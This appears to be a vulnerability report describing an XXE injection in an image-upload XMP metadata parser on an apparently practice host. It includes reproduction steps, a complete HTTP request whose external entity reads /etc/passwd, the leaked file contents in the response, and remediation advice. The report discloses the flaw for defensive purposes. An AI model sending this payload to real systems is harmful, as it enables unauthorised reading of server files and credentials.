## Title
NexusHub - XML External Entity (XXE) Injection and Local File Read in Avatar XMP Metadata Parser

## Description
**Affected URL:** https://images.pwnedbox.site/index.php

An XML External Entity (XXE) injection vulnerability exists in the **Upload Avatar** XMP metadata parser (`POST /index.php`) on `images.pwnedbox.site`. When a user uploads an avatar image or submits embedded XMP/XML metadata (`Content-Type: application/xml`), the backend parses the `<x:xmpmeta>` XML packet with external entity resolution enabled (`xmp_parsed: true`) and returns the extracted metadata string inside the JSON response (`metadata`). Because DTD declarations and external entities are not disabled, an attacker can define a `SYSTEM` entity referencing local server files (`file:///etc/passwd`) inside the XMP payload to read sensitive files directly from the host filesystem.

## Steps to Reproduce
1. Log in to `https://images.pwnedbox.site/index.php` (`Chris Park`, `chris.p@nexushub.io`) and navigate to **Settings > Profile**.
2. Upload an avatar image under **Upload Avatar** and intercept the `POST /index.php` metadata parsing request in Burp Suite.
3. Send the request to Burp Repeater with `Content-Type: application/xml` and submit an `<?xpacket>` XMP payload containing a `DOCTYPE` declaration defining `<!ENTITY payload SYSTEM "file:///etc/passwd">`, referencing `&payload;` inside `<x:xmpmeta>`.
4. Send the modified request and inspect the `HTTP/2 200 OK` `application/json` response to view the full contents of `/etc/passwd` disclosed inside the `metadata` field.

## POC (Proof of Concept)
**Target Endpoint:** `https://images.pwnedbox.site/index.php`

**HTTP Request:**
```http
POST /index.php HTTP/2
Host: images.pwnedbox.site
Cookie: PHPSESSID=ce8bba3fe4007ea5d38f0f1d358cb053
Content-Type: application/xml
Content-Length: 476

<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?>
<!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
<x:xmpmeta xmlns:x="adobe:ns:meta/">
  &payload;
  <rdf:RDF xmlns:rdf="[http://www.w3.org/1999/02/22-rdf-syntax-ns#](http://www.w3.org/1999/02/22-rdf-syntax-ns#)">
    <rdf:Description rdf:about="" xmlns:dc="[http://purl.org/dc/elements/1.1/](http://purl.org/dc/elements/1.1/)">
      <dc:creator>Chris Park</dc:creator>
      <dc:description>Profile avatar</dc:description>
    </rdf:Description>
  </rdf:RDF>
</x:xmpmeta>
<?xpacket end="w"?>
```

**HTTP Response Snippet:**
```json
{
  "status": "processed",
  "avatar_updated": true,
  "xmp_parsed": true,
  "metadata": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\n...\n\nChris Park\nProfile avatar"
}
```

**Visual Evidence:**
- NexusHub **Account Settings** page (`images.pwnedbox.site/index.php`) showing the **Upload Avatar** feature.
  <img width="1910" height="795" alt="image" src="https://github.com/user-attachments/assets/a3c9fef0-c73c-4a98-aa5e-09784272f1a1" /><br><br>

- Burp Suite Repeater sending `POST /index.php` (`application/xml`) with an XMP payload referencing `file:///etc/passwd` and returning the contents of `/etc/passwd` inside the JSON `metadata` response.
  <img width="1023" height="464" alt="image" src="https://github.com/user-attachments/assets/fc6e70d5-d9ce-4171-a946-e4983ec09811" /><br>


## Impact
Because the XMP/XML parser resolves arbitrary external entities and reflects extracted metadata in the API response:
- **Arbitrary Local File Disclosure:** Attackers can read sensitive local files from the server filesystem, including `/etc/passwd`, application source code, database credentials, and environment configuration files.
- **Out-of-Band Interaction & Server-Side Request Forgery (SSRF):** As demonstrated by the `oob` DNS interaction telemetry (`collaborator.oastify.com`), attackers can also trigger outbound DNS/HTTP requests to internal services and cloud metadata endpoints.

## Remediation
1. **Disable External Entities and DTDs in XMP/XML Parsers:** Configure the XML parser used to extract XMP metadata from uploaded images to reject `DOCTYPE` declarations and disable external entity loading (`LIBXML_NONET`).
2. **Strip Image Metadata Before Processing:** Use a hardened image processing library (such as `libvips` or GD/Imagick with XML/XMP coders disabled) to re-encode uploaded JPEG/PNG avatars and strip embedded XMP packets rather than parsing raw XML metadata directly.
